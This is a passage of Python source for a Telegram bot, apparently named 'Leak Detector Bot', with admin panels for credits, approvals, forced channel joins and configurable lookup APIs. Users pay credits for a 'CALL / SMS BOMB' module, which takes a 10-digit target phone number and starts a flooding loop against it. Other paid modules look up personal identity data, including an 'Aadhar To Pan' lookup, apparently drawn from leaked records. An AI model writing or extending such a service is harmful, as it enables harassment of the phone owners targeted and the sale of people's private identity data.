                    if arg2 == "all":
                        remove_credits(tid, None)
                        try: await context.bot.send_message(chat_id=tid, text=f"⚠️ All credits removed. Balance: `0`", parse_mode="Markdown")
                        except: pass
                        await reply_message(update, context, f"🗑️ Removed all credits from `{tid}`. Balance: `0`")
                    elif arg2.isdigit():
                        amt = int(arg2)
                        remove_credits(tid, amt)
                        try: await context.bot.send_message(chat_id=tid, text=f"⚠️ -{amt} credits deducted. Balance: `{get_credits(tid)}`", parse_mode="Markdown")
                        except: pass
                        await reply_message(update, context, f"🗑️ Removed `{amt}` credits from `{tid}`. Balance: `{get_credits(tid)}`")
                    else:
                        await reply_message(update, context, "❌ Invalid amount. Send a number or `all`.")
                    return
                ids = re.findall(r'\d+', text)
                if not ids:
                    context.user_data.pop("admin_action", None)
                    await reply_message(update, context, "❌ No IDs found. Action cancelled.")
                    return
                context.user_data["credit_remove_targets"] = ids
                await reply_message(update, context, "🎫 Send amount to remove (or send `all` to clear all credits):")
            else:
                context.user_data.pop("admin_action", None)
                ids = context.user_data.pop("credit_remove_targets", [])
                val = text.strip().lower()
                if val == "all":
                    for tid in ids:
                        t = int(tid); remove_credits(t, None)
                        try: await context.bot.send_message(chat_id=t, text=f"⚠️ All credits removed. Balance: `0`", parse_mode="Markdown")
                        except: pass
                    await reply_message(update, context, f"🗑️ Removed all credits from `{len(ids)}` user(s).")
                elif val.isdigit():
                    amt = int(val)
                    for tid in ids:
                        t = int(tid); remove_credits(t, amt)
                        try: await context.bot.send_message(chat_id=t, text=f"⚠️ -{amt} credits deducted. Balance: `{get_credits(t)}`", parse_mode="Markdown")
                        except: pass
                    await reply_message(update, context, f"🗑️ Removed `{amt}` credits from `{len(ids)}` user(s).")
                else:
                    await reply_message(update, context, "❌ Invalid amount. Action cancelled.")
            return
        elif a == "user_details" and text.isdigit():
            context.user_data.pop("admin_action", None); t = int(text)
            ud2 = get_user_data(t); au = load_all_users().get(str(t), {}); a_info = load_approvals().get(str(t), {})
            s = "✅ Approved" if is_user_approved(t) else ("🚫 Blocked" if t in load_blocked() else "⏳ Pending")
            if t in ADMIN_IDS or t in load_extra_admins(): s = "👑 Admin"
            exp_txt = ""
            if a_info.get("expires"): exp_txt = f"\n⏰ Expires: `{to_ist_str(a_info['expires'])}`"
            elif a_info.get("duration_days", 0) == 0 and a_info.get("approved"): exp_txt = "\n⏰ Permanent"
            refs_count = len(load_referrals().get(str(t), []))
            msg = (f"👤 **USER**\n\n🆔 `{t}`\n📛 {au.get('full_name','N/A')}\n🌐 @{au.get('username','N/A')}\n"
                   f"🔥 **💳 Credits: `{ud2.get('bomb_credits',0)}`** 🔥\n🔗 Referrals: `{refs_count}`\n📊 {s}{exp_txt}")
            await reply_message(update, context, msg); return
        elif a == "promote_with_perm" and text.isdigit():
            perm2 = context.user_data.pop("promote_perm", "full"); context.user_data.pop("admin_action", None)
            t = int(text)
            if t in ADMIN_IDS: await reply_message(update, context, "ℹ️ Super Admin."); return
            ea = load_extra_admins(); ea.add(t); save_extra_admins(ea); perms = load_admin_perms(); perms[str(t)] = perm2; save_admin_perms(perms)
            await reply_message(update, context, f"👑 `{t}` promoted!"); return
        elif a == "demote_admin" and text.isdigit():
            context.user_data.pop("admin_action", None); t = int(text)
            if t in ADMIN_IDS: await reply_message(update, context, "⚠️ Cannot demote."); return
            ea = load_extra_admins(); ea.discard(t); save_extra_admins(ea)
            await reply_message(update, context, f"🚫 `{t}` demoted."); return
        elif a == "add_link_name":
            context.user_data["new_link_name"] = text; context.user_data["admin_action"] = "add_link_url"
            await reply_message(update, context, f"🔗 **2/4** Send **URL**:"); return
        elif a == "add_link_url":
            if not (text.startswith("http://") or text.startswith("https://")):
                await reply_message(update, context, "❌ Must start with http:// or https://"); return
            context.user_data["new_link_url"] = text; context.user_data["admin_action"] = "add_link_btn_text"
            await reply_message(update, context, f"🔗 **3/4** Send **button text**:"); return
        elif a == "add_link_btn_text":
            context.user_data["new_link_btn_text"] = text; context.user_data["admin_action"] = "add_link_message"
            await reply_message(update, context, f"🔗 **4/4** Send **message**:"); return
        elif a == "add_link_message":
            name = context.user_data.pop("new_link_name", None); url = context.user_data.pop("new_link_url", None)
            btn = context.user_data.pop("new_link_btn_text", "Open Link"); context.user_data.pop("admin_action", None)
            if not name or not url: return
            lb = load_link_buttons(); lb[name] = {"url": url, "btn_text": btn, "message": text, "created": now_ist().isoformat()}; save_link_buttons(lb); invalidate_menu_cache()
            kb = [[InlineKeyboardButton(f"🌐 {btn}", url=url)]]
            try: await context.bot.send_message(chat_id=uid, text=text, reply_markup=InlineKeyboardMarkup(kb), parse_mode="Markdown", disable_web_page_preview=True)
            except: pass
            await reply_message(update, context, f"✅ **LINK CREATED**\n📛 `{name}`", reply_markup=get_keyboard(uid)); return
        elif a == "add_button_name":
            context.user_data["new_button_name"] = text; context.user_data["admin_action"] = "add_button_api"
            await reply_message(update, context, f"➕ **2/3** Send API URL (`{{input}}` or `skip`):"); return
        elif a == "add_button_api":
            context.user_data["new_button_api"] = "" if text.lower() == "skip" else text; context.user_data["admin_action"] = "add_button_prompt"
            await reply_message(update, context, "➕ **3/3** Send prompt (or `default`):"); return
        elif a == "add_button_prompt":
            nm = context.user_data.pop("new_button_name", None); api = context.user_data.pop("new_button_api", ""); context.user_data.pop("admin_action", None)
            if not nm: return
            cb = load_custom_buttons(); entry = {"api": api}
            if text.lower() != "default": entry["prompt"] = text
            cb[nm] = entry; save_custom_buttons(cb); invalidate_menu_cache()
            await reply_message(update, context, f"✅ Created `{nm}`", reply_markup=get_keyboard(uid)); return
        elif a == "replace_api_value":
            target = context.user_data.get("replace_api_target")
            if not target:
                context.user_data.pop("admin_action", None)
                return
            new_url = text.strip()
            if not new_url.startswith(("http://", "https://")):
                await reply_message(update, context, "❌ **Invalid URL.** Must start with `http://` or `https://`.\n\nSend again (or `/cancel`):")
                return
            context.user_data.pop("replace_api_target", None); context.user_data.pop("admin_action", None)
            set_api_override(target, new_url)
            preview = build_api_url(new_url, "SAMPLE")
            disp = LOOKUP_TO_DISPLAY.get(target, target)
            warn = ""
            if "SAMPLE" not in preview:
                warn = "\n\n⚠️ <b>Warning:</b> Input value was NOT inserted into this URL! End it with <code>=</code> or add a placeholder like <code>{q}</code> / <code>{}</code>."
            await safe_reply_html(
                update,
                f"✅ <b>API Replaced!</b>\n"
                f"🔧 <b>Button:</b> {html.escape(disp)} (<code>{html.escape(target)}</code>)\n"
                f"🔗 <b>Template:</b> <code>{html.escape(new_url)}</code>\n"
                f"🧪 <b>Preview:</b> <code>{html.escape(preview)}</code>"
                f"{warn}"
            )
            return
        elif a == "set_prompt_value":
            target = context.user_data.pop("set_prompt_target", None); context.user_data.pop("admin_action", None)
            if not target: return
            set_button_prompt(target, text); await reply_message(update, context, f"✏️ Set `{target}`."); return
        elif a == "hide_field_value":
            target = context.user_data.pop("hide_field_target", None); context.user_data.pop("admin_action", None)
            if not target: return
            raw_fields = [f.strip() for f in re.split(r'[,;\n]+', text) if f.strip()]
            if not raw_fields:
                await reply_message(update, context, "⚠️ No valid field names provided.")
                return
            if target == "__global__":
                h = load_hidden_fields()
                for rf in raw_fields:
                    h.add(rf)
                save_hidden_fields(h)
                added_str = ", ".join(f"`{f}`" for f in raw_fields)
                await reply_message(update, context, f"🙈 **Hidden Globally:**\n{added_str}")
            else:
                for rf in raw_fields:
                    set_button_hidden_field(target, rf)
                added_str = ", ".join(f"`{f}`" for f in raw_fields)
                disp = LOOKUP_TO_DISPLAY.get(target, target) if "LOOKUP_TO_DISPLAY" in globals() else target
                await reply_message(update, context, f"🙈 **Hidden for {disp} (`{target}`):**\n{added_str}")
            return
        elif a == "set_global_addword":
            context.user_data.pop("admin_action", None); set_add_word("__global__", text); await reply_message(update, context, f"📝 Global:\n\n`{text}`"); return
        elif a == "set_button_addword":
            target = context.user_data.pop("addword_target", None); context.user_data.pop("admin_action", None)
            if not target: return
            set_add_word(target, text); await reply_message(update, context, f"📝 Set `{target}`."); return
        elif a == "setword_value":
            target = context.user_data.pop("setword_target", None); context.user_data.pop("admin_action", None)
            if not target: return
            set_set_word(target, text); await reply_message(update, context, f"🎯 Set `{target}`."); return
        elif a == "setword_spec_value":
            target = context.user_data.get("setword_spec_target")
            if not target: return
            context.user_data["setword_spec_value_input"] = text; context.user_data["admin_action"] = "setword_spec_message"
            await reply_message(update, context, f"🎯 Send response:"); return
        elif a == "setword_spec_message":
            target = context.user_data.pop("setword_spec_target", None); value = context.user_data.pop("setword_spec_value_input", None); context.user_data.pop("admin_action", None)
            if not target or not value: return
            add_specific_set_word(target, value, text); await reply_message(update, context, "✅ Added"); return
        elif a == "json_add_key":
            target = context.user_data.get("json_add_target")
            if not target: return
            context.user_data["json_add_key_input"] = text; context.user_data["admin_action"] = "json_add_value"
            await reply_message(update, context, f"📝 Send value:"); return
        elif a == "json_add_value":
            target = context.user_data.pop("json_add_target", None); key = context.user_data.pop("json_add_key_input", None); context.user_data.pop("admin_action", None)
            if not target or not key: return
            set_json_add(target, key, text); await reply_message(update, context, "✅ Added"); return
        elif a == "protect_value":
            target = context.user_data.pop("protect_target", None); context.user_data.pop("admin_action", None)
            if not target: return
            protect_value(target, text); await reply_message(update, context, f"🛡️ Protected."); return
        elif a == "unhide_field":
            context.user_data.pop("admin_action", None)
            cmd = text.strip().lower()
            if cmd == "reset_default":
                save_hidden_fields(DEFAULT_HIDDEN)
                await reply_message(update, context, "🔄 **Hidden fields reset to defaults.**")
                return
            if cmd == "clear_all":
                save_hidden_fields([])
                pb = load_per_button()
                pb["hidden"] = {}
                save_per_button(pb)
                await reply_message(update, context, "🗑️ **All hidden fields cleared! All fields are now visible.**")
                return

            raw_fields = [f.strip() for f in re.split(r'[,;\n]+', text) if f.strip()]
            if not raw_fields:
                await reply_message(update, context, "⚠️ Send field name(s) to unhide.")
                return

            unhidden_report = []
            not_found_report = []

            for rf in raw_fields:
                if ":" in rf:
                    b_part, f_part = rf.split(":", 1)
                    b_part = b_part.strip()
                    f_part = f_part.strip()
                    if remove_button_hidden_field(b_part, f_part):
                        disp = LOOKUP_TO_DISPLAY.get(b_part, b_part) if "LOOKUP_TO_DISPLAY" in globals() else b_part
                        unhidden_report.append(f"`{f_part}` (from `{disp}`)")
                    else:
                        not_found_report.append(f"`{rf}`")
                else:
                    rem_places = remove_hidden_field_everywhere(rf)
                    if rem_places:
                        unhidden_report.append(f"`{rf}` (from {', '.join(rem_places)})")
                    else:
                        not_found_report.append(f"`{rf}`")

            reply_parts = []
            if unhidden_report:
                reply_parts.append("👁️ **Unhidden successfully (now visible):**\n" + "\n".join(f"• {x}" for x in unhidden_report))
            if not_found_report:
                reply_parts.append("ℹ️ **Not found in hidden fields:**\n" + "\n".join(f"• {x}" for x in not_found_report))

            await reply_message(update, context, "\n\n".join(reply_parts) or "ℹ️ No changes made.")
            return
        elif a == "add_forcejoin":
            context.user_data.pop("admin_action", None)
            parts = [x.strip() for x in text.split("|") if x.strip()]
            if len(parts) == 1:
                raw_cid = parts[0]
                cid_norm = _normalize_fj_chat_id(raw_cid)
                if isinstance(cid_norm, str) and cid_norm.startswith("@"):
                    link = f"https://t.me/{cid_norm[1:]}"
                    name = cid_norm[1:]
                elif raw_cid.startswith(("http://", "https://", "t.me/", "telegram.me/")):
                    link = _normalize_fj_link(raw_cid)
                    slug = _link_public_slug(link)
                    if not slug:
                        await reply_message(update, context, "❌ Private link ke saath Chat ID bhi bhejein:\n`-1001234567890 | https://t.me/+InviteLink | Name`")
                        return
                    raw_cid = "@" + slug
                    name = slug
                else:
                    await reply_message(update, context, "❌ Format:\n`@channelusername`\nya\n`Chat_ID | Link | Name`")
                    return
            elif len(parts) == 2:
                raw_cid, link = parts[0], _normalize_fj_link(parts[1])
                slug = _link_public_slug(link)
                name = slug or str(raw_cid).lstrip("@")
            elif len(parts) == 3:
                raw_cid, link, name = parts[0], _normalize_fj_link(parts[1]), parts[2]
            else:
                await reply_message(update, context, "❌ Format:\n`@skylerdarkhub`\nya\n`@skylerdarkhub | https://t.me/skylerdarkhub | skylerdarkhub`")
                return
            if not link.startswith(("http://", "https://", "tg://")):
                await reply_message(update, context, "❌ Link must start with `https://t.me/...`")
                return
            cid = _normalize_fj_chat_id(raw_cid)
            if not isinstance(cid, int) and not (isinstance(cid, str) and cid.startswith("@")):
                await reply_message(update, context, "❌ Chat ID must be numeric (e.g. `-1001234567890`) or `@username`.")
                return
            status_note = ""
            m, resolved_cid, err = await _resolve_and_check_member(context.bot, cid, context.bot.id, link=link)
            if err is not None:
                status_note = (
                    f"\n\n⚠️ <b>Warning:</b> Bot could not check this chat!\n"
                    f"<i>{html.escape(str(err)[:180])}</i>\n"
                    f"👉 Make sure the bot is added as <b>Admin</b> and the Chat ID is correct (don't use your personal User ID!)."
                )
            else:
                auto_fixed = str(resolved_cid) != str(cid)
                cid = resolved_cid
                st_raw = _extract_member_status(m)
                if st_raw in ("administrator", "creator"):
                    status_note = "\n\n✅ <b>Verified:</b> Bot is Admin in this channel/group!"
                else:
                    status_note = (
                        f"\n\n⚠️ <b>Warning:</b> Bot status is <code>{html.escape(st_raw)}</code> (not Admin).\n"
                        f"👉 Please promote the bot to <b>Admin</b>, otherwise verification will fail!"
                    )
                if auto_fixed:
                    status_note += f"\n🛠️ <i>Auto-corrected Chat ID to <code>{html.escape(str(cid))}</code> using channel link.</i>"
                try:
                    chat = await context.bot.get_chat(cid)
                    if getattr(chat, "id", None) is not None:
                        cid = chat.id
                    title = getattr(chat, "title", "") or ""
                    uname = getattr(chat, "username", "") or ""
                    if len(parts) == 1 and title:
                        name = title
                    if title:
                        extra = f" (@{html.escape(uname)})" if uname else ""
                        status_note += f"\n📢 <b>Actual Chat:</b> {html.escape(title)}{extra}"
                    slug = _link_public_slug(link)
                    if slug and uname and slug != uname.lower():
                        status_note += (
                            f"\n\n🚨 <b>MISMATCH WARNING!</b>\n"
                            f"Link points to <code>@{html.escape(slug)}</code>, but Chat ID is <code>@{html.escape(uname)}</code>!\n"
                            f"Users will join the wrong channel and Verify will fail."
                        )
                except Exception:
                    pass
            js = load_force_joins()
            replaced = False
            for existing in js:
                if str(existing.get("chat_id")) == str(cid) or (link and _normalize_fj_link(existing.get("link", "")).lower() == link.lower()):
                    existing["link"] = link; existing["name"] = name; existing["chat_id"] = cid
                    replaced = True; break
            if not replaced:
                js.append({"chat_id": cid, "link": link, "name": name})
            save_force_joins(js)
            action_lbl = "Updated" if replaced else "Added"
            await safe_reply_html(
                update,
                f"✅ <b>Force Join {action_lbl}!</b>\n"
                f"📛 <b>Name:</b> {html.escape(name)}\n"
                f"🆔 <b>Chat ID:</b> <code>{html.escape(str(cid))}</code>\n"
                f"🔗 <b>Link:</b> {html.escape(link)}"
                f"{status_note}"
            )
            return
        elif a == "grant_dm" and text.isdigit():
            context.user_data.pop("admin_action", None); d = load_dm_perm(); d.add(int(text)); save_dm_perm(d)
            await reply_message(update, context, f"🔓 DM granted."); return
        elif a == "revoke_dm" and text.isdigit():
            context.user_data.pop("admin_action", None); d = load_dm_perm(); d.discard(int(text)); save_dm_perm(d)
            await reply_message(update, context, f"🔒 DM revoked."); return

    if util_btn == "stop_bomb":
        if uid in active_bombs:
            context.user_data["stop_bomb"] = True
            await reply_message(update, context, "🛑 Stopping...", reply_markup=get_keyboard(uid))
        else: await reply_message(update, context, "❌ No bomb.", reply_markup=get_keyboard(uid))
        return

    if context.user_data.get("bomb_mode"):
        if not context.user_data.pop("bomb_mode", None): return
        phone = ''.join(filter(str.isdigit, text))
        if len(phone) < 10: await reply_message(update, context, "❌ 10-digit required."); return
        if uid in active_bombs: await reply_message(update, context, "⏳ Already bombing."); return
        if not perm:
            if get_credits(uid) <= 0:
                await show_approval_required(update); return
            remove_credits(uid, 1); left = get_credits(uid)
        else: left = "∞"
        track_button_use("bomb")
        msg = await reply_message(update, context, f"💣 **BOMB ACTIVATED**\n📞 `{phone}`\n🎫 Left: `{left}`\n\n⏳ Press **🛑 Stop Bomb**", reply_markup=get_stop_keyboard())
        context.user_data["stop_bomb"] = False
        active_bombs[uid] = asyncio.create_task(bomb_loop(update, context, phone, msg))
        return

    active_lt = get_active_lookup(context, uid)
    if active_lt:
        set_active_lookup(context, uid, active_lt)
        await perform_lookup(update, context, active_lt, text); return

    matched_lt = resolve_lookup_button(text)
    if matched_lt:
        set_active_lookup(context, uid, matched_lt)
        await reply_message(update, context, get_button_prompt(matched_lt)); return

    cb = load_custom_buttons()
    cb_key = resolve_dict_button(text, cb)
    if cb_key:
        if cb[cb_key].get("api"):
            set_active_lookup(context, uid, f"custom_{cb_key}")
            prompt = cb[cb_key].get("prompt") or get_button_prompt(f"custom_{cb_key}")
            await reply_message(update, context, prompt if prompt != "📝 Send the required input:" else f"⚙️ **{cb_key}**\n\nSend input:")
        else: await reply_message(update, context, f"⚙️ **{cb_key}** – Info-only.")
        return

    lb_all = load_link_buttons()
    lb_key = resolve_dict_button(text, lb_all)
    if lb_key:
        e = lb_all[lb_key]; kb = [[InlineKeyboardButton(e.get("btn_text", "Open Link"), url=e["url"])]]
        try: await update.message.reply_text(e.get("message", "Click below:"), reply_markup=InlineKeyboardMarkup(kb), parse_mode="Markdown", disable_web_page_preview=True)
        except: await update.message.reply_text(e.get("message", "Click below:"), reply_markup=InlineKeyboardMarkup(kb), disable_web_page_preview=True)
        return

    if util_btn == "owner":
        cfg = load_config()
        o_uname = cfg.get('owner_username', 'Skyler7565').lstrip('@')
        o_disp = html.escape(cfg.get('owner_display', f'@{o_uname}'))
        o_u_html = html.escape(o_uname)
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton(f"💬 Message @{o_uname}", url=f"https://t.me/{o_uname}")],
        ])
        await reply_message(update, context,
            f"╭───────────────────────╮\n"
            f"│ 👑 <b>BOT OWNER</b>\n"
            f"╰───────────────────────╯\n"
            f"<blockquote>👤 <b>Owner:</b> <a href=\"https://t.me/{o_u_html}\">{o_disp}</a></blockquote>\n\n"
            f"<i>Tap the button below to message directly.</i>",
            reply_markup=kb, parse_mode="HTML")
    elif util_btn == "help":
        await reply_message(update, context,
            f"╭───────────────────────╮\n"
            f"│ ℹ️ <b>HELP &amp; MODULES GUIDE</b>\n"
            f"╰───────────────────────╯\n"
            f"<b>Available Modules:</b>\n"
            f"<blockquote>{html.escape(build_features_list())}</blockquote>\n\n"
            f"<b>Credits &amp; Access:</b>\n"
            f"<blockquote>💳 <b>Cost:</b> 1 credit per successful lookup\n"
            f"🛡️ <b>Guarantee:</b> 0 credit charged on errors / no data\n"
            f"🔗 <b>Refer &amp; Earn:</b> Free credits for every referral\n"
            f"🎟️ <b>Redeem Code:</b> Instant bonus credits\n"
            f"❌ <b>Cancel:</b> Type <code>/cancel</code> anytime</blockquote>"
            f"{powered_by_html(prefix=chr(10)*2)}",
            reply_markup=get_keyboard(uid), parse_mode="HTML")
    elif util_btn == "account":
        s = "✅ Approved (Unlimited)" if is_user_approved(uid) else "💳 Credit-Based"
        if is_admin(uid): s = "👑 Administrator"
        if uid in load_blocked(): s = "🚫 Blocked"
        gm = load_global_mode()
        if gm.get("everyone_approved") and s == "💳 Credit-Based": s = "🟢 Global Free Access"
        a_info = load_approvals().get(str(uid), {}); exp_txt = ""
        if a_info.get("expires"): exp_txt = f"\n⏰ <b>Expires:</b> <code>{html.escape(to_ist_str(a_info['expires']))}</code>"
        elif a_info.get("duration_days", 0) == 0 and a_info.get("approved"): exp_txt = "\n⏰ <b>Validity:</b> Permanent"
        refs_count = len(load_referrals().get(str(uid), []))
        await reply_message(update, context,
            f"╭───────────────────────╮\n"
            f"│ 👤 <b>MY ACCOUNT</b>\n"
            f"╰───────────────────────╯\n"
            f"<blockquote>🆔 <b>User ID:</b> <code>{uid}</code>\n"
            f"📛 <b>Name:</b> {html.escape(user.full_name or 'N/A')}\n"
            f"🌐 <b>Username:</b> @{html.escape(user.username or 'N/A')}\n"
            f"📊 <b>Status:</b> {s}{exp_txt}\n"
            f"💰 <b>Credits:</b> <code>{get_credits(uid)}</code>\n"
            f"🔗 <b>Referrals:</b> <code>{refs_count}</code></blockquote>",
            reply_markup=get_keyboard(uid), parse_mode="HTML")
    elif util_btn == "admin":
        if is_admin(uid):
            await reply_message(update, context, get_admin_panel_header(), reply_markup=get_cached_menu(), include_user_tag=False)
        else:
            await reply_message(update, context, "🚫 *Admin access required.*", reply_markup=get_keyboard(uid))
    elif util_btn == "bomb":
        if not perm and get_credits(uid) <= 0:
            await show_approval_required(update); return
        context.user_data["bomb_mode"] = True
        await reply_message(update, context, "💣 *CALL / SMS BOMB*\n━━━━━━━━━━━━━━━━━━━━\n🎯 Send a 10-digit target number (or `/cancel`):")
    else:
        logger.info(f"unmatched_message | uid={uid} | is_admin={is_admin(uid)} | chat={chat_type} | text={text!r}")
        await reply_message(update, context, "⚠️ *Please select a module from the menu below.*", reply_markup=get_keyboard(uid))

# ==================== CHAT MEMBER ====================
async def on_my_chat_member(update: Update, context: ContextTypes.DEFAULT_TYPE):
    cm = update.my_chat_member
    if not cm: return
    if cm.new_chat_member.status in ["member", "administrator", "creator"]:
        groups = load_group_track(); cid = str(cm.chat.id)
        groups[cid] = {"title": cm.chat.title or "Unknown", "type": cm.chat.type, "added_at": groups.get(cid, {}).get("added_at", now_ist().isoformat()), "searches": groups.get(cid, {}).get("searches", 0), "last_active": now_ist().isoformat()}
        save_group_track(groups); logger.info(f"Bot added: {cm.chat.title}")

# ==================== LIFECYCLE ====================
async def approval_cleanup_loop():
    while True:
        try:
            removed = cleanup_expired_approvals()
            if removed > 0: logger.info(f"🧹 Cleaned {removed}")
        except Exception as e: logger.error(f"Cleanup: {e}")
        await asyncio.sleep(3600)

async def ensure_default_force_joins_on_startup(bot):
    joins = load_force_joins()
    if not joins:
        joins = [dict(x) for x in DEFAULT_FORCE_JOINS]
        save_force_joins(joins)
        logger.info("📢 Seeded default Force Join channel: @skylerdarkhub")
    changed = False
    for ch in joins:
        raw_cid = ch.get("chat_id", "")
        link = ch.get("link", "")
        m, resolved_cid, err = await _resolve_and_check_member(bot, raw_cid, bot.id, link=link)
        if err is not None:
            logger.warning(
                f"⚠️ Force Join startup check FAILED for {ch.get('name')} ({raw_cid} / {link}): {err} "
                f"— make sure the bot is Admin in the channel!"
            )
            continue
        bst = _extract_member_status(m)
        if bst not in ("administrator", "creator"):
            logger.warning(
                f"⚠️ Force Join bot is NOT Admin in {ch.get('name')} ({resolved_cid}) — status={bst}. "
                f"Promote the bot to Admin or verification will fail!"
            )
        else:
            logger.info(f"✅ Force Join verified: {ch.get('name')} ({resolved_cid}) — bot status={bst}")
        try:
            chat = await bot.get_chat(resolved_cid)
            canon_id = getattr(chat, "id", resolved_cid)
            if str(canon_id) != str(raw_cid):
                ch["chat_id"] = canon_id
                changed = True
        except Exception:
            if str(resolved_cid) != str(raw_cid):
                ch["chat_id"] = resolved_cid
                changed = True
    if changed:
        save_force_joins(joins)

async def post_init(application: Application):
    await application.bot.set_my_commands([
        BotCommand("start", "Launch bot & refresh menu"),
        BotCommand("menu", "Refresh keyboard buttons"),
        BotCommand("cancel", "Cancel current action"),
        BotCommand("addcredits", "Admin: Add credits"),
        BotCommand("removecredits", "Admin: Remove credits"),
    ])
    sync_all_users()
    await ensure_default_force_joins_on_startup(application.bot)
    await get_aio_session(); asyncio.create_task(approval_cleanup_loop())
    flat_btns = [b for row in build_main_buttons(0) for b in row]
    hidden_btns = sorted(load_hidden_buttons())
    logger.info(
        f"✅ Leak Detector Bot initialized (DATA_DIR={DATA_DIR}, users={len(load_all_users())}, "
        f"menu_buttons={len(flat_btns)}, aadhar_to_pan={'🔄 Aadhar To Pan' in flat_btns}, "
        f"force_joins={len(load_force_joins())}, hidden={hidden_btns})"
    )

async def cancel_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    context.user_data["__uid"] = uid
    clear_user_pending_actions(context)
    await reply_message(update, context, "🚫 **Action cancelled.**", reply_markup=get_keyboard(uid), include_user_tag=False)

async def menu_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user; uid = user.id
    context.user_data["__uid"] = uid
    clear_user_pending_actions(context)
    track_user(user); track_group(update.effective_chat)
    mt = load_maintenance()
    if mt.get("enabled") and not is_admin(uid):
        await reply_message(update, context, mt.get("message", "🛠️ Maintenance."), include_user_tag=False); return
    if not await enforce_force_join_message(update, context, heading="Join Required!"):
        return
    await reply_message(update, context, "📋 *Menu refreshed!* Select any module below:", reply_markup=get_keyboard(uid))

async def post_shutdown(application: Application): await close_aio_session()

# ==================== FLASK ====================
app_flask = Flask(__name__)
@app_flask.route("/")
def home(): return "OK"

def run_flask():
    port = int(os.getenv("PORT", 8080))
    app_flask.run(host="0.0.0.0", port=port, threaded=True, use_reloader=False)

async def addcredits_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_admin(uid): return
    if len(context.args) < 2: await reply_message(update, context, "ℹ️ Usage: `/addcredits <id> <amt>`"); return
    try:
        t = int(context.args[0]); a = int(context.args[1]); add_credits(t, a)
        try: await context.bot.send_message(chat_id=t, text=f"🎉 +{a} credits! Balance: `{get_credits(t)}`")
        except: pass
        await reply_message(update, context, f"✅ +`{a}` → `{t}`. Balance: `{get_credits(t)}`")
    except: await reply_message(update, context, "❌ Invalid input.")

async def fjdebug_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_admin(uid):
        return
    js = load_force_joins()
    if not js:
        await safe_reply_html(update, "📭 <b>No Force Join channels configured.</b>")
        return
    test_uid = int(context.args[0]) if (context.args and context.args[0].isdigit()) else None
    lines = ["🩺 <b>FORCE JOIN DIAGNOSTICS</b>", "━━━━━━━━━━━━━━━━━━━━", ""]
    for i, ch in enumerate(js, 1):
        lines.append(f"<b>#{i}</b>\n" + await _diagnose_fj_channel(context.bot, ch, test_user_id=test_uid))
        lines.append("")
    if test_uid is None:
        lines.append("<i>Usage: <code>/fjdebug &lt;user_id&gt;</code> to check a user's exact status.</i>")
    await safe_reply_html(update, "\n".join(lines)[:4000])

async def removecredits_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_admin(uid): return
    if len(context.args) < 1:
        await reply_message(update, context, "ℹ️ Usage: `/removecredits <id> [amt/all]`")
        return
    try:
        t = int(context.args[0])
        if len(context.args) >= 2:
            arg = context.args[1].lower()
            if arg == "all":
                remove_credits(t, None)
                try: await context.bot.send_message(chat_id=t, text=f"⚠️ All credits removed. Balance: `0`")
                except: pass
                await reply_message(update, context, f"🗑️ Removed all credits from `{t}`. Balance: `0`")
            elif arg.isdigit():
                amt = int(arg)
                remove_credits(t, amt)
                try: await context.bot.send_message(chat_id=t, text=f"⚠️ -{amt} credits deducted. Balance: `{get_credits(t)}`")
                except: pass
                await reply_message(update, context, f"🗑️ -`{amt}` credits from `{t}`. Balance: `{get_credits(t)}`")
            else:
                await reply_message(update, context, "❌ Invalid amount. Send a number or `all`.")
        else:
            remove_credits(t, None)
            try: await context.bot.send_message(chat_id=t, text=f"⚠️ All credits removed. Balance: `0`")
            except: pass
            await reply_message(update, context, f"🗑️ Removed all credits from `{t}`. Balance: `0`")
    except:
        await reply_message(update, context, "❌ Invalid user ID.")

# ==================== MAIN ====================
def main():
    threading.Thread(target=run_flask, daemon=True, name="flask").start()
    application = (Application.builder().token(BOT_TOKEN).post_init(post_init).post_shutdown(post_shutdown).concurrent_updates(True).build())
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("menu", menu_command))
    application.add_handler(CommandHandler("cancel", cancel_command))
    application.add_handler(CommandHandler("fjdebug", fjdebug_command))
    application.add_handler(CommandHandler("addcredits", addcredits_command))
    application.add_handler(CommandHandler("removecredits", removecredits_command))
    application.add_handler(ChatMemberHandler(on_my_chat_member, ChatMemberHandler.MY_CHAT_MEMBER))
    application.add_handler(CallbackQueryHandler(verify_callback, pattern="^verify_join$"))
    application.add_handler(CallbackQueryHandler(rc_download_callback, pattern="^rcdl_"))
    application.add_handler(CallbackQueryHandler(my_profile_user_callback, pattern="^my_profile_user$"))
    application.add_handler(CallbackQueryHandler(ipaid_callback, pattern="^ipaid_request$"))
    application.add_handler(CallbackQueryHandler(show_referral_callback, pattern="^show_referral$"))
    application.add_handler(CallbackQueryHandler(show_ref_link_callback, pattern="^show_ref_link$"))
    application.add_handler(CallbackQueryHandler(admin_callback,
        pattern="^admin_|^delbtn_|^delfj_|^hidefield:|^addwordbtn:|^setwordbtn:|^setwordspecbtn:|"
                "^protectbtn:|^grouponlybtn:|^jsonadd:|^delaw:|^delsw:|^delssw:|^delprot:|^deljson:|"
                "^remsw_|^replapi:|^undoapi:|^setprompt:|^promoteperm:|^recent:|^delbomb:|^hidebtn:|^showbtn:|"
                "^dellink:|^delpay:|^appdur:|^pp_|^delplan:|^setprefix:"))
    application.add_handler(MessageHandler(filters.PHOTO, handle_photo))
    application.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    logger.info("🔍 Leak Detector Bot running")
    application.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    main()